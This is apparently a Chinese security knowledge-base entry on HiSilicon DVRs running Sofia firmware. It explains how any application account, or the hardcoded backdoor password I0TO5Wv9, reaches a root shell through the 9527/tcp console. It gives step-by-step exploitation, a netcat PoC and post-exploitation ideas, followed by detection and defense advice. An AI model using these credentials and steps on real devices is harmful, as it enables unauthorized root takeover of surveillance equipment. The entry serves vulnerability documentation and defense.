---
id: iot-hisilicon-dvr-9527-console-any-account-root-shell
title: HiSilicon DVR 9527/tcp 应用控制台：任意低权限应用账号登录后用 shell 命令即得 root shell
type: scenario
domain: iot
path: iot
technique: hisilicon-sofia-9527-console-shell-root
tags:
- iot
- dvr
- hisilicon
- console
- privilege-escalation
- root-shell
- authentication
- firmware
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1334
  verified_at: '2026-12-16T21:44:52+08:00'
  notes: 已对照原文全文核对：9527/tcp 应用控制台登录提示、任意已定义应用凭据可登录、shell 命令得 root shell、admin/I0TO5Wv9 登录回显均与原文一致；原文无受影响版本与 CVE 编号。
url: /docs/iot/iot-hisilicon-dvr-9527-console-any-account-root-shell/
draft: false
kb_aliases:
- HiSilicon DVR 9527 控制台
- Sofia console shell root
- 9527/tcp root shell
- 任意应用账户提权 root
- DVR 应用控制台提权
---

## 一句话结论

9527/tcp 上 Sofia（`/var/Sofia`）提供的应用控制台接受“任何已定义的应用凭据”登录，且登录后内置的 `shell` 命令直接给出设备 root shell（设备无权限分离、仅 root 一个系统用户）；任何持低权限应用账号（或叠加通用后门密码 `I0TO5Wv9`）且能连通 9527 端口的攻击者，一步即从应用用户升级为 root 完全控制。

## 原理

- **服务形态**：9527/tcp 是 nmap 标为 `unknown` 的隐蔽端口；raw netcat 直连会看到应用日志输出与 username/password 登录提示，属于 `/var/Sofia` 的应用控制台而非操作系统登录。
- **认证门形同虚设**：原文实测“使用任何已定义的应用凭据登录都有效”——只要在应用账户体系里有任何一个账号（默认/低权限/普通用户均可）就能进控制台；再叠加硬编码通用密码 `I0TO5Wv9` 时甚至无需已知账号。
- **shell 命令直通 root**：登录后 `help` 列出可用命令，其中 `shell` 直接为设备提供 root shell。设备 `/etc/passwd` 仅 root 一个用户，全部进程以 root 运行，所以控制台的“应用命令”权限实际等于本地 root。
- **严重性**：任意低权限应用用户不应获得设备 root shell，属于设计性权限提升；且与 Web/RTSP 共用应用凭据，普通摄像头查看账号也可能借此提权。

## 触发条件

- 目标是运行 Sofia 固件的 HiSilicon DVR/NVR（hi3520d），9527/tcp 可达。
- 攻击者拥有至少一个任意合法应用账号（低权限即可；或使用后门通用密码 `I0TO5Wv9`）。
- 控制台未限制来源 IP、未移除 `shell` 命令。

## 利用步骤

1. 端口扫描发现 9527/tcp open unknown（nmap 服务识别为 unknown）。
2. `nc <ip> 9527` 连接，读取应用日志与 `username:`/`password:` 提示。
3. 输入任意已定义的应用账号（原文用 admin / `I0TO5Wv9`）。
4. 登录成功后执行 `help` 查看命令列表；执行 `shell`。
5. 得到 root shell，可继续后渗透（挂 NFS、`cat /dev/mtdblockX` 取固件、起 dropbear 反向隧道等）。

## PoC

```
$ nc 192.168.88.127 9527
username:admin
password:I0TO5Wv9
login(admin, ******, Console, address:)
admin$ shell
# 设备 root shell
```

## 变体与关联

- 凭据来源：[[iot-hisilicon-dvr-sofia-hardcoded-password-i0to5wv9]]（任意用户名 + `I0TO5Wv9`）。
- 其他未授权/提权入口：[[iot-hisilicon-dvr-telnet-hardcoded-root-des-hash-xc3511]]（Telnet root）、[[iot-hisilicon-dvr-uc-httpd-get-path-stack-overflow-arm-shellcode]]（Web 栈溢出未授权 RCE）。
- 关联：[[iot-hisilicon-dvr-uc-httpd-directory-traversal-arbitrary-read]]。
- 变体：控制台输出来源于同一 Sofia 进程的应用日志，可用作指纹（看到 `login(... Console ...)` 一类回显即可确认）。

## 检测与防御

- 检测：扫描/连接 9527/tcp 后出现 `login(`/`Console` 回显；应用日志中登录后紧跟 `shell`、`help` 等控制台命令；同一 IP 用普通账号登录 9527。
- 防御：控制台默认关闭或只监听/绑定本机管理网；删除 `shell` 等直通系统命令；控制台进程降权运行并做应用用户与系统权限分离；修改默认/后门密码无效时必须依赖固件修复（厂商无补丁则隔离）。
